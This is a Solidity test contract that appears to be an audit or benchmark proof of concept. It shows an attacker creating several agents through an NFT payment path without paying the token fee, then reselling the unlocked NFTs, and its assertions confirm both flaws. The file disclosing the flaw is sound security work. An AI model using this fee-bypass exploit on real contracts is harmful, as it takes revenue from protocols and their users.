// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L11b3_r4 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA77AC4);
    address attacker2 = address(0xA77AC5);
    uint256 constant K = 3;
    uint256 constant FEE = 100e18;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);
        for (uint256 i = 1; i <= K; i++) {
            nft.mint(attacker, i);
        }
        // a paying user for comparison: token path charges FEE per agent
        mockToken.mint(address(this), FEE);
        mockToken.approve(address(blueprint), FEE);
    }

    function _attack() private {
        vm.startPrank(attacker);
        for (uint256 i = 1; i <= K; i++) {
            bytes32 pid = keccak256(abi.encodePacked("project", i));
            blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", i);
        }
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("broken_invariant", 1);
        _attacker(attacker);
        _attacker(attacker2);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        // baseline: token path charges FEE for one agent
        bytes32 payPid = keccak256("paid");
        mockToken.mint(address(this), FEE);
        blueprint.createAgentWithToken(payPid, "proposal", address(0), "server", address(mockToken));
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), FEE, "token path should charge fee");

        _attack();

        // Attacker created K agents with zero token payment (K*FEE avoided)
        assertEq(blueprint.totalDeploymentRequest(), K + 1);
        assertEq(mockToken.balanceOf(attacker), 0);
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), FEE, "NFT path paid nothing");

        // Broken invariant: NFTs used as payment are not escrowed/locked.
        // Attacker can freely transfer them away (resell) right after agent creation.
        vm.prank(attacker);
        nft.transferFrom(attacker, attacker2, 1);
        assertEq(nft.ownerOf(1), attacker2, "NFT not locked after agent creation");
        assertEq(nft.ownerOf(2), attacker, "NFT not locked after agent creation");
        assertEq(nft.ownerOf(3), attacker, "NFT not locked after agent creation");
    }
}

